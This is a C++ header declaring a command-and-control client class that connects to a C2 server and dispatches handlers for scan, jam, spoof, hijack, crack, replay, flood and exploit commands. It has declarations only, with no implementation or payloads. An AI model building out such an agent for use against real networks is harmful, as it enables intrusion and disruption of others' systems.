#ifndef COMMAND_CONTROL_H
#define COMMAND_CONTROL_H

#include <string>
#include <map>
#include <boost/asio.hpp>
#include <boost/shared_ptr.hpp>
#include <boost/enable_shared_from_this.hpp>
#include <boost/bind.hpp>
#include <boost/function.hpp>


using boost::asio::ip::tcp;

class CommandControl {
public:
    CommandControl(const std::string& server, int port);
    ~CommandControl();

    bool connect();
    void disconnect();
    bool isConnected() const;
    std::string getSessionID() const;
    std::string getEncryptionKey() const;
    void send(const std::string& message);
    std::string receive();
    void run();

private:
    void generateSessionID();
    void generateEncryptionKey();
    void initializeCommandHandlers();
    std::string encryptMessage(const std::string& message);
    std::string decryptMessage(const std::string& encrypted);
    std::string handleCommand(const std::string& command_type, const std::string& command_args);
    std::string handleScanCommand(const std::string& args);
    std::string handleJamCommand(const std::string& args);
    std::string handleSpoofCommand(const std::string& args);
    std::string handleHijackCommand(const std::string& args);
    std::string handleDecryptCommand(const std::string& args);
    std::string handleEncryptCommand(const std::string& args);
    std::string handleCrackCommand(const std::string& args);
    std::string handleReplayCommand(const std::string& args);
    std::string handleFloodCommand(const std::string& args);
    std::string handleExploitCommand(const std::string& args);
    std::string handleStatusCommand(const std::string& args);
    std::string handleHelpCommand(const std::string& args);
    std::string handleExitCommand(const std::string& args);

    std::string c2_server;
    int c2_port;
    std::string session_id;
    std::string encryption_key;
    bool connected;
    boost::asio::io_service io_service;
    boost::shared_ptr<tcp::socket> socket;
    std::map<std::string, boost::function<std::string(const std::string&)>> command_handlers;
};

#endif // COMMAND_CONTROL_H
